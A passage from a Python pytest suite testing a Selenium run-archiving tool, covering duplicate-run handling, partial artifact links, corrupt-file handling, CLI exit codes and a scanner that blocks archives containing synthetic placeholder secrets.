        assert m2["metrics"]["executed"] == 124
        assert m2["suites"]["unauthenticated"]["present"] is False

        # Neither suite provides results -> NO_REPORTS_AVAILABLE without fabricating metrics
        r3 = archive_selenium_run(
            archive_root=root,
            run_number=12,
            run_id="100003",
            commit_sha="aaaa1111bbbb2222cccc3333dddd4444eeee5555",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=tmp_path / "nonexistent_a",
            auth_dir=tmp_path / "nonexistent_b",
            no_auth_job_status="failure",
            auth_job_status="failure",
            generated_at_utc="2026-12-12T11:00:00Z",
        )
        assert r3["completeness"] == "NO_REPORTS_AVAILABLE"
        m3 = json.loads((root / "history" / "2026-12-12_run-12" / "metrics.json").read_text(encoding="utf-8"))
        assert m3["metrics"]["passed"] is None
        assert m3["metrics"]["overall_pass_pct"] is None
        assert m3["metrics"]["gate_verdict"] == "INCONCLUSIVE / NO_REPORTS_AVAILABLE"

    def test_33_deduplication_new_attempt_directory_and_no_historical_overwrite(self, tmp_path: Path):
        from e2e.reporting.archive import ArchiveExistsError, archive_selenium_run

        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)

        first = archive_selenium_run(
            archive_root=root,
            run_number=13,
            run_id="200013",
            run_attempt=1,
            commit_sha="1111222233334444555566667777888899990000",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=auth_dir,
            generated_at_utc="2026-12-12T12:00:00Z",
        )
        assert first["status"] == "archived"

        # Exact duplicate (run_id, run_attempt) is idempotently skipped
        dup = archive_selenium_run(
            archive_root=root,
            run_number=13,
            run_id="200013",
            run_attempt=1,
            commit_sha="1111222233334444555566667777888899990000",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=auth_dir,
            generated_at_utc="2026-12-12T12:01:00Z",
        )
        assert dup["status"] == "skipped_duplicate"

        # New attempt for same run gets separate _attempt-2 directory
        attempt2 = archive_selenium_run(
            archive_root=root,
            run_number=13,
            run_id="200013",
            run_attempt=2,
            commit_sha="1111222233334444555566667777888899990000",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=auth_dir,
            generated_at_utc="2026-12-12T12:05:00Z",
        )
        assert attempt2["status"] == "archived"
        assert attempt2["run_key"] == "2026-12-12_run-13_attempt-2"
        assert (root / "history" / "2026-12-12_run-13" / "summary.md").is_file()
        assert (root / "history" / "2026-12-12_run-13_attempt-2" / "summary.md").is_file()

        # Pre-existing directory with different run_id refuses to overwrite
        with pytest.raises(ArchiveExistsError):
            archive_selenium_run(
                archive_root=root,
                run_number=13,
                run_id="999999",
                run_attempt=1,
                commit_sha="1111222233334444555566667777888899990000",
                branch="feat/selenium-e2e-framework",
                no_auth_dir=no_auth_dir,
                auth_dir=auth_dir,
                generated_at_utc="2026-12-12T12:10:00Z",
            )

    def test_34_secret_scanner_detects_html_markdown_entity_xlsx_cell_zip_xml_and_prohibited_files(
        self, tmp_path: Path
    ):
        import zipfile
        from openpyxl import Workbook
        from e2e.reporting.archive import SecretScanError, archive_selenium_run, scan_archive_directory

        synth_pw = "SynthQaPass_998877!"
        synth_email = "qa-synthetic@example.test"
        synth_secrets = {"QA_PASSWORD": synth_pw, "QA_EMAIL": synth_email}

        # 1. Plain HTML & Markdown secret detection (never exposes matched secret in error text)
        d1 = tmp_path / "scan_html_md"
        d1.mkdir()
        (d1 / "summary.md").write_text(f"Leaked email {synth_email}\n", encoding="utf-8")
        (d1 / "report.html").write_text(f"<p>Bearer abcdefghijklmnopqrstuvwxyz123456</p>", encoding="utf-8")
        f1 = scan_archive_directory(d1, runtime_secrets=synth_secrets)
        assert any(p == "summary.md" and r == "runtime_secret:QA_EMAIL" for p, r in f1)
        assert any(p == "report.html" and r == "bearer_token" for p, r in f1)
        err_msg = str(SecretScanError(f1))
        assert synth_email not in err_msg

        # 2. HTML entity-encoded secret detection
        d2 = tmp_path / "scan_entity"
        d2.mkdir()
        encoded_pw = "".join(f"&#{ord(ch)};" for ch in synth_pw)
        (d2 / "report.html").write_text(f"<div>{encoded_pw}</div>", encoding="utf-8")
        f2 = scan_archive_directory(d2, runtime_secrets=synth_secrets)
        assert any(p == "report.html" and r == "runtime_secret:QA_PASSWORD" for p, r in f2)

        # 3. XLSX cell-value secret detection
        d3 = tmp_path / "scan_xlsx_cell"
        d3.mkdir()
        wb = Workbook()
        wb.active.append(["Header", "Value"])
        wb.active.append(["Leak", f"token={synth_pw}"])
        wb.save(d3 / "Automation_Test_Report.xlsx")
        f3 = scan_archive_directory(d3, runtime_secrets=synth_secrets)
        assert any("Automation_Test_Report.xlsx" in p and r == "runtime_secret:QA_PASSWORD" for p, r in f3)

        # 4. XLSX ZIP XML metadata/member secret detection
        d4 = tmp_path / "scan_xlsx_xml"
        d4.mkdir()
        wb2 = Workbook()
        wb2.active.append(["Clean"])
        wb2.properties.description = "service_role key hidden in workbook properties"
        xlsx_path = d4 / "Summary_Report.xlsx"
        wb2.save(xlsx_path)
        with zipfile.ZipFile(xlsx_path, "a") as zf:
            zf.writestr("xl/customXml/item1.xml", "<root>ghp_1234567890abcdefghij1234567890</root>")
        f4 = scan_archive_directory(d4, runtime_secrets=synth_secrets)
        assert any(r == "supabase_service_role" for _, r in f4)
        assert any("xl/customXml/item1.xml" in p and r == "github_token" for p, r in f4)

        # 5. Prohibited screenshot & log files rejected
        d5 = tmp_path / "scan_prohibited"
        (d5 / "screenshots").mkdir(parents=True)
        (d5 / "screenshots" / "err.png").write_bytes(b"png")
        (d5 / "console.log").write_text("log", encoding="utf-8")
        f5 = scan_archive_directory(d5)
        assert any(r == "prohibited_directory" for _, r in f5)
        assert any(r == "prohibited_file_type:.log" for _, r in f5)

        # 6. Archive failure leaves source Selenium results.json untouched & writes nothing to archive_root
        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path, with_failure=True)
        orig_results_json = (auth_dir / "results.json").read_text(encoding="utf-8")
        # Inject synthetic secret into HTML artifact to trigger archive failure
        html_path = auth_dir / "report.html"
        html_path.write_text(html_path.read_text(encoding="utf-8") + f"<!-- {synth_pw} -->", encoding="utf-8")
        with pytest.raises(SecretScanError):
            archive_selenium_run(
                archive_root=root,
                run_number=14,
                run_id="200014",
                commit_sha="1111222233334444555566667777888899990000",
                branch="feat/selenium-e2e-framework",
                no_auth_dir=no_auth_dir,
                auth_dir=auth_dir,
                generated_at_utc="2026-12-12T13:00:00Z",
                runtime_secrets=synth_secrets,
            )
        assert not (root / "history" / "2026-12-12_run-14").exists()
        assert (auth_dir / "results.json").read_text(encoding="utf-8") == orig_results_json

    def test_35_g1_partial_suite_artifacts_emit_only_present_links(self, tmp_path: Path):
        from e2e.reporting.archive import archive_selenium_run

        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)
        # Remove Excel files from authenticated suite and HTML+Summary Excel from unauthenticated suite
        (auth_dir / "Automation_Test_Report.xlsx").unlink()
        (auth_dir / "Summary_Report.xlsx").unlink()
        (no_auth_dir / "report.html").unlink()
        (no_auth_dir / "Summary_Report.xlsx").unlink()

        res = archive_selenium_run(
            archive_root=root,
            run_number=15,
            run_id="200015",
            commit_sha="1111222233334444555566667777888899990000",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=no_auth_dir,
            auth_dir=auth_dir,
            no_auth_job_status="success",
            auth_job_status="success",
            generated_at_utc="2026-12-12T14:00:00Z",
        )
        assert res["status"] == "archived"
        run_md = (root / "history" / "2026-12-12_run-15" / "summary.md").read_text(encoding="utf-8")
        latest_md = (root / "latest-summary.md").read_text(encoding="utf-8")

        for doc in (run_md, latest_md):
            assert "/authenticated/report.html" in doc
            assert "/authenticated/Automation_Test_Report.xlsx" not in doc
            assert "/authenticated/Summary_Report.xlsx" not in doc
            assert "/unauthenticated/Automation_Test_Report.xlsx" in doc
            assert "/unauthenticated/report.html" not in doc
            assert "/unauthenticated/Summary_Report.xlsx" not in doc

    def test_36_g2_secret_in_generated_readme_or_index_prevents_publication(self, tmp_path: Path):
        from e2e.reporting.archive import SecretScanError, archive_selenium_run

        synth_secret = "SynthReadmeSecret_445566!"
        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)

        # Case 1: Secret in existing README.md blocks archival before writing anything
        orig_index = (root / "index.json").read_text(encoding="utf-8")
        (root / "README.md").write_text(
            (root / "README.md").read_text(encoding="utf-8") + f"\n<!-- {synth_secret} -->\n",
            encoding="utf-8",
        )
        with pytest.raises(SecretScanError) as exc_info:
            archive_selenium_run(
                archive_root=root,
                run_number=16,
                run_id="200016",
                commit_sha="1111222233334444555566667777888899990000",
                branch="feat/selenium-e2e-framework",
                no_auth_dir=no_auth_dir,
                auth_dir=auth_dir,
                generated_at_utc="2026-12-12T15:00:00Z",
                runtime_secrets={"QA_PASSWORD": synth_secret},
            )
        assert synth_secret not in str(exc_info.value)
        assert not (root / "history" / "2026-12-12_run-16").exists()
        assert (root / "index.json").read_text(encoding="utf-8") == orig_index

        # Case 2: Secret in index.json entry blocks publication before writing anything
        root2 = self._seed_archive_root(tmp_path / "r2")
        orig_index2 = (root2 / "index.json").read_text(encoding="utf-8")
        with pytest.raises(SecretScanError):
            archive_selenium_run(
                archive_root=root2,
                run_number=17,
                run_id="200017",
                commit_sha="1111222233334444555566667777888899990000",
                branch=f"feat/{synth_secret}",
                no_auth_dir=no_auth_dir,
                auth_dir=auth_dir,
                generated_at_utc="2026-12-12T15:05:00Z",
                runtime_secrets={"QA_PASSWORD": synth_secret},
            )
        assert not (root2 / "history" / "2026-12-12_run-17").exists()
        assert (root2 / "index.json").read_text(encoding="utf-8") == orig_index2

    def test_37_malformed_or_encrypted_xlsx_and_corrupt_results_json(self, tmp_path: Path):
        from e2e.reporting.archive import SecretScanError, archive_selenium_run, scan_archive_directory

        # 1. Malformed / OLE2-encrypted (non-ZIP) .xlsx must fail closed
        bad_dir = tmp_path / "bad_xlsx"
        bad_dir.mkdir()
        # OLE2 Compound File Binary magic header (typical of encrypted .xlsx)
        (bad_dir / "Summary_Report.xlsx").write_bytes(b"\xd0\xcf\x11\xe0\xa1\xb1\x1a\xe1" + b"\x00" * 64)
        findings = scan_archive_directory(bad_dir)
        assert any(p == "Summary_Report.xlsx" and r in {"corrupt_xlsx", "corrupt_xlsx_zip"} for p, r in findings)

        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)
        (auth_dir / "Summary_Report.xlsx").write_bytes(b"NOT_A_VALID_ZIP_OR_XLSX")
        with pytest.raises(SecretScanError):
            archive_selenium_run(
                archive_root=root,
                run_number=18,
                run_id="200018",
                commit_sha="1111222233334444555566667777888899990000",
                branch="feat/selenium-e2e-framework",
                no_auth_dir=no_auth_dir,
                auth_dir=auth_dir,
                generated_at_utc="2026-12-12T16:00:00Z",
            )
        assert not (root / "history" / "2026-12-12_run-18").exists()

        # 2. Corrupt / truncated results.json handled safely without crashing
        corrupt_no_auth = tmp_path / "corrupt_no_auth"
        corrupt_auth = tmp_path / "corrupt_auth"
        corrupt_no_auth.mkdir()
        corrupt_auth.mkdir()
        (corrupt_no_auth / "results.json").write_text("{truncated json...", encoding="utf-8")
        (corrupt_auth / "results.json").write_text("", encoding="utf-8")
        res = archive_selenium_run(
            archive_root=root,
            run_number=19,
            run_id="200019",
            commit_sha="1111222233334444555566667777888899990000",
            branch="feat/selenium-e2e-framework",
            no_auth_dir=corrupt_no_auth,
            auth_dir=corrupt_auth,
            no_auth_job_status="failure",
            auth_job_status="failure",
            generated_at_utc="2026-12-12T16:05:00Z",
        )
        assert res["completeness"] == "NO_REPORTS_AVAILABLE"

    def test_38_archive_cli_main_exit_codes_0_2_and_3(self, tmp_path: Path, monkeypatch, capsys):
        from e2e.reporting.archive import main as archive_main

        root = self._seed_archive_root(tmp_path)
        no_auth_dir, auth_dir = self._generate_suite_artifacts(tmp_path)

        # Exit 0: clean archival
        rc0 = archive_main(
            [
                "--archive-root", str(root),
                "--no-auth-dir", str(no_auth_dir),
                "--auth-dir", str(auth_dir),
                "--run-number", "20",
                "--run-id", "200020",
                "--commit-sha", "1111222233334444555566667777888899990000",
                "--branch", "feat/selenium-e2e-framework",
                "--generated-at-utc", "2026-12-12T17:00:00Z",
            ]
        )
        assert rc0 == 0
        out0 = json.loads(capsys.readouterr().out)
        assert out0["status"] == "archived"

        # Exit 0: duplicate (run_id, run_attempt) idempotent skip
        rc0_dup = archive_main(
            [
                "--archive-root", str(root),
                "--no-auth-dir", str(no_auth_dir),
                "--auth-dir", str(auth_dir),
                "--run-number", "20",
                "--run-id", "200020",
                "--commit-sha", "1111222233334444555566667777888899990000",
                "--branch", "feat/selenium-e2e-framework",
                "--generated-at-utc", "2026-12-12T17:00:00Z",
            ]
        )
        assert rc0_dup == 0
        assert json.loads(capsys.readouterr().out)["status"] == "skipped_duplicate"

        # Exit 3: ArchiveExistsError (directory exists with different run_id)
        rc3 = archive_main(
            [
                "--archive-root", str(root),
                "--no-auth-dir", str(no_auth_dir),
                "--auth-dir", str(auth_dir),
                "--run-number", "20",
                "--run-id", "999020",
                "--commit-sha", "1111222233334444555566667777888899990000",
                "--branch", "feat/selenium-e2e-framework",
                "--generated-at-utc", "2026-12-12T17:00:00Z",
            ]
        )
        assert rc3 == 3
        capsys.readouterr()

        # Exit 2: SecretScanError (never prints secret value on stderr)
        synth_pw = "SynthCliSecret_778899!"
        monkeypatch.setenv("QA_PASSWORD", synth_pw)
        html_p = auth_dir / "report.html"
        html_p.write_text(html_p.read_text(encoding="utf-8") + f"<!-- {synth_pw} -->", encoding="utf-8")
        rc2 = archive_main(
            [
                "--archive-root", str(root),
                "--no-auth-dir", str(no_auth_dir),
                "--auth-dir", str(auth_dir),
                "--run-number", "21",
                "--run-id", "200021",
                "--commit-sha", "1111222233334444555566667777888899990000",
                "--branch", "feat/selenium-e2e-framework",
                "--generated-at-utc", "2026-12-12T17:05:00Z",
            ]
        )
        assert rc2 == 2
        err2 = capsys.readouterr().err
        assert "runtime_secret:QA_PASSWORD" in err2
        assert synth_pw not in err2
